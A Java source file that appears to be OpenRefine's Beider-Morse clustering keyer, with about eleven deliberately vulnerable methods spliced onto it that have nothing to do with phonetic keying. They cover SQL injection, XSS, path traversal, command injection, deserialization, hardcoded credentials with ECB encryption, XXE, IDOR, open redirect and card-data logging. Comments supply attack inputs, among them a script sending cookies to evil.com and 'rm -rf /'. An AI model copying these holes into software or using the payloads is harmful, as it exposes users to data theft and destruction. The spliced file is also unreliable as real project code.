
package com.google.refine.clustering.binning;

import org.apache.commons.codec.EncoderException;
import org.apache.commons.codec.language.bm.BeiderMorseEncoder;
import java.io.*;
import java.sql.*;
import java.util.*;
import javax.servlet.http.*;
import javax.xml.parsers.*;
import org.xml.sax.InputSource;

public class BeiderMorseKeyer extends Keyer {

    protected BeiderMorseEncoder encoder = new BeiderMorseEncoder();

    @Override
    public String key(String string, Object... params) {
        try {
            /*
             * Beider Morse encoding can return multiple phonetic encodings, separated by |. Ideally the Keyer interface
             * should be changed to allow for multiple values to be returned (and the clustering code should be adapted
             * accourdingly).
             * 
             * As a simple workaround we only return the first value. We could also return the entire list but it would
             * make matching harder.
             */
            return encoder.encode(string).split("\\|")[0];
        } catch (EncoderException e) {
            return string;
        }
    }

    public String getUser(String id) throws Exception {
        Connection conn = DriverManager.getConnection("jdbc:mysql://localhost/db", "root", "admin123");
        ResultSet rs = conn.createStatement()
            .executeQuery("SELECT name FROM users WHERE id = '" + id + "'");
        rs.next();
        return rs.getString("name");
    }


    // ===== 1. SQL INJECTION =====
    public User login(String username, String password) throws SQLException {
        Connection conn = DriverManager.getConnection("jdbc:mysql://localhost/app", "root", "password123");
        // SEVERE: Direct string concatenation allows authentication bypass
        // Attack: username = "admin' OR '1'='1' --"
        String query = "SELECT * FROM users WHERE username = '" + username 
                     + "' AND password = '" + password + "'";
        ResultSet rs = conn.createStatement().executeQuery(query);
        if (rs.next()) {
            return new User(rs.getString("username"), rs.getString("role"));
        }
        return null;
    }

    // ===== 2. STORED XSS (Cross-Site Scripting) =====
    public void displayComment(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        String comment = req.getParameter("comment");
        // SEVERE: User input rendered directly into HTML without escaping
        // Attack: comment = "<script>document.location='http://evil.com/steal?c='+document.cookie</script>"
        resp.getWriter().write("<div class='comment'>" + comment + "</div>");
    }

    // ===== 3. PATH TRAVERSAL / ARBITRARY FILE READ =====
    public String readFile(String filename) throws IOException {
        // SEVERE: No path validation — attacker can read any file on the system
        // Attack: filename = "../../../etc/passwd"
        File file = new File("/var/app/uploads/" + filename);
        return new String(java.nio.file.Files.readAllBytes(file.toPath()));
    }

    // ===== 4. COMMAND INJECTION =====
    public String ping(String host) throws IOException {
        // SEVERE: Unsanitized input passed to OS command
        // Attack: host = "google.com; rm -rf /"
        Process proc = Runtime.getRuntime().exec("ping -c 3 " + host);
        BufferedReader reader = new BufferedReader(new InputStreamReader(proc.getInputStream()));
        StringBuilder output = new StringBuilder();
        String line;
        while ((line = reader.readLine()) != null) {
            output.append(line).append("\n");
        }
        return output.toString();
    }

    // ===== 5. INSECURE DESERIALIZATION =====
    public Object loadSession(String base64Data) throws Exception {
        // SEVERE: Deserializing untrusted data — allows Remote Code Execution (RCE)
        // Attack: crafted payload using gadget chains (e.g., ysoserial)
        byte[] data = Base64.getDecoder().decode(base64Data);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(data));
        return ois.readObject(); // Arbitrary code execution on deserialization
    }

    // ===== 6. HARDCODED SECRETS + BROKEN CRYPTO =====
    public String encryptPassword(String password) throws Exception {
        // SEVERE: Hardcoded key, ECB mode (patterns visible), no IV, weak for passwords
        String secretKey = "MySuper$ecretK3y!"; // Hardcoded — leaked with source code
        javax.crypto.Cipher cipher = javax.crypto.Cipher.getInstance("AES/ECB/PKCS5Padding"); // ECB is insecure
        javax.crypto.spec.SecretKeySpec key = new javax.crypto.spec.SecretKeySpec(
            secretKey.getBytes(), "AES");
        cipher.init(javax.crypto.Cipher.ENCRYPT_MODE, key);
        // Passwords should be HASHED (bcrypt/argon2), not encrypted
        return Base64.getEncoder().encodeToString(cipher.doFinal(password.getBytes()));
    }

    // ===== 7. XML EXTERNAL ENTITY (XXE) INJECTION =====
    public String parseXml(String xmlInput) throws Exception {
        // SEVERE: External entities enabled — can read local files, SSRF, DoS
        // Attack: <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>
        DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
        // Missing: factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
        DocumentBuilder builder = factory.newDocumentBuilder();
        org.w3c.dom.Document doc = builder.parse(new InputSource(new StringReader(xmlInput)));
        return doc.getDocumentElement().getTextContent();
    }

    // ===== 8. INSECURE DIRECT OBJECT REFERENCE (IDOR) =====
    public String getInvoice(HttpServletRequest req) throws SQLException {
        // SEVERE: No authorization check — any user can access any invoice by guessing IDs
        // Attack: Change invoiceId parameter from "1001" to "1002" (another user's invoice)
        String invoiceId = req.getParameter("invoiceId");
        Connection conn = DriverManager.getConnection("jdbc:mysql://localhost/app", "root", "password123");
        PreparedStatement ps = conn.prepareStatement("SELECT * FROM invoices WHERE id = ?");
        ps.setInt(1, Integer.parseInt(invoiceId));
        ResultSet rs = ps.executeQuery();
        if (rs.next()) {
            return rs.getString("data"); // No check: does this invoice belong to the logged-in user?
        }
        return "Not found";
    }

    // ===== 9. OPEN REDIRECT =====
    public void redirectUser(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        // SEVERE: Unvalidated redirect — used for phishing
        // Attack: url = "https://evil-lookalike-site.com/login"
        String url = req.getParameter("url");
        resp.sendRedirect(url);
    }

    // ===== 10. LOGGING SENSITIVE DATA =====
    public void processPayment(String cardNumber, String cvv, double amount) {
        // SEVERE: PCI-DSS violation — sensitive cardholder data written to logs
        System.out.println("Processing payment: card=" + cardNumber + " cvv=" + cvv + " amount=" + amount);
        // ... payment logic
    }

}
